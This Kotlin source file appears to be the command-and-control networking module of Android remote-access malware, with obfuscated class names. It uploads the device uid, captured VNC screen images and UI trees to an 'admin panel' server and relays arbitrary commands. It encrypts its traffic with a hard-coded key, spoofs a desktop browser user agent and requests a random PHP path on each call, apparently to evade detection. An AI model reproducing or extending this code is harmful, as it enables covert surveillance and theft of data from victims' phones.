package com.xxx.zzz.socketsp

import com.xxx.zzz.aall.gsonllll.googlepp.Gsonq
import com.xxx.zzz.aall.okhttp3ll.MediaTypeza
import com.xxx.zzz.aall.okhttp3ll.OkHttpClientza
import com.xxx.zzz.aall.okhttp3ll.RequestBodyza
import com.xxx.zzz.aall.okhttp3ll.Requestza
import com.xxx.zzz.globp.CommonParamsvc
import com.xxx.zzz.globp.Constantsfd
import com.xxx.zzz.globp.SharedPreferencess
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONObject
import java.io.IOException
import java.net.ConnectException
import java.net.MalformedURLException
import java.net.Proxy
import java.util.*
import java.util.concurrent.TimeUnit

object apiRequestHttpNm {

    private val PLAIN_MEDIA_TYPE = MediaTypeza.parse("text/plain; charset=utf-8")
    private const val UA =
        "Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/53.0.2785.116 Safari/537.36"

    private val directClient: OkHttpClientza by lazy {
        OkHttpClientza.Builder()
            .connectTimeout(15, TimeUnit.SECONDS)
            .readTimeout(15, TimeUnit.SECONDS)
            .writeTimeout(15, TimeUnit.SECONDS)
            .build()
    }

    @Volatile
    private var cachedProxyKey: String = ""

    @Volatile
    private var cachedProxyClient: OkHttpClientza? = null

    private fun getHttpClient(proxy: Proxy?): OkHttpClientza {
        if (proxy == null) return directClient
        val key = proxy.toString()
        val existing = cachedProxyClient
        if (existing != null && cachedProxyKey == key) return existing
        val created = OkHttpClientza.Builder()
            .proxy(proxy)
            .connectTimeout(45, TimeUnit.SECONDS)
            .readTimeout(45, TimeUnit.SECONDS)
            .writeTimeout(45, TimeUnit.SECONDS)
            .build()
        cachedProxyKey = key
        cachedProxyClient = created
        return created
    }

    private suspend fun doInBackground(url: String?, parametr: String?): String {
        var resultString = ""
        withContext(Dispatchers.IO) {
            try {
                val myURL = url ?: return@withContext
                try {
                    val data = parametr?.toByteArray(Charsets.UTF_8) ?: byteArrayOf()
                    val proxy = IOSocketyt.resolveTransportProxy(myURL)
                    val client = getHttpClient(proxy)
                    val body = RequestBodyza.create(PLAIN_MEDIA_TYPE, data)
                    val req = Requestza.Builder()
                        .url(myURL)
                        .header("User-Agent", UA)
                        .post(body)
                        .build()

                    client.newCall(req).execute().use { resp ->
                        if (resp.code() == 200) {
                            resultString = resp.body()?.string() ?: ""
                        }
                    }
                } catch (e: MalformedURLException) {
                    IOSocketyt.sendLogs("", Gsonq().toJson(e.localizedMessage), "error")
                } catch (e: IllegalArgumentException) {
                    IOSocketyt.sendLogs("", Gsonq().toJson(e.localizedMessage), "error")
                } catch (e: ConnectException) {
                    e.printStackTrace()
                } catch (e: IOException) {
                    e.printStackTrace()
                }
            } catch (e: Exception) {
                IOSocketyt.sendLogs("", Gsonq().toJson(e.localizedMessage), "error")
            }
        }
        return resultString
    }

    suspend fun vnc(vnc_image: String?, tree: String?): String {
        val data = JSONObject()
        val params = CommonParamsvc(SharedPreferencess.getAppContext()!!)
        data.put("uid", params.uid)
        data.put("command", "imgtr")

        tree?.let {
            data.put("vnc_tree", tree)
        }
        vnc_image?.let {
            data.put("vnc_image", vnc_image)
        }

        return if(vnc_image == null && tree == null) {
            ""
        } else {
            httpRequest(data.toString())
        }
    }

    suspend fun command(command: JSONObject): String {
        return httpRequest(command.toString())
    }

    private suspend fun httpRequest(parms: String?, url: String? = null): String {
        val baseUrl = (url ?: SharedPreferencess.urlAdminPanel).ifBlank { Constantsfd.DEVELOPMENT_SERVER }.trimEnd('/')
        val URL = baseUrl + "/php/" + randomString(Random().nextInt(20) + 1) + ".php/"
        return sendRequest(URL, parms)
    }

    private fun randomString(length: Int): String {
        val chars = "qwertyuiopasdfghjklzxcvbnm1234567890"
        val rand = Random()
        val buf = StringBuilder()
        for (i in 0 until length) {
            buf.append(chars[rand.nextInt(chars.length)])
        }
        return buf.toString()
    }

    private suspend fun sendRequest(url: String?, parametr: String?): String {
        val param = com.xxx.zzz.clipherp.Cryptorpo.encrypt(parametr ?: "", Constantsfd.k)
        val out = doInBackground(url, param)
        return try {
            com.xxx.zzz.clipherp.Cryptorpo.decrypt(out, Constantsfd.k)
        } catch (x: Exception) {
            ""
        }
    }

}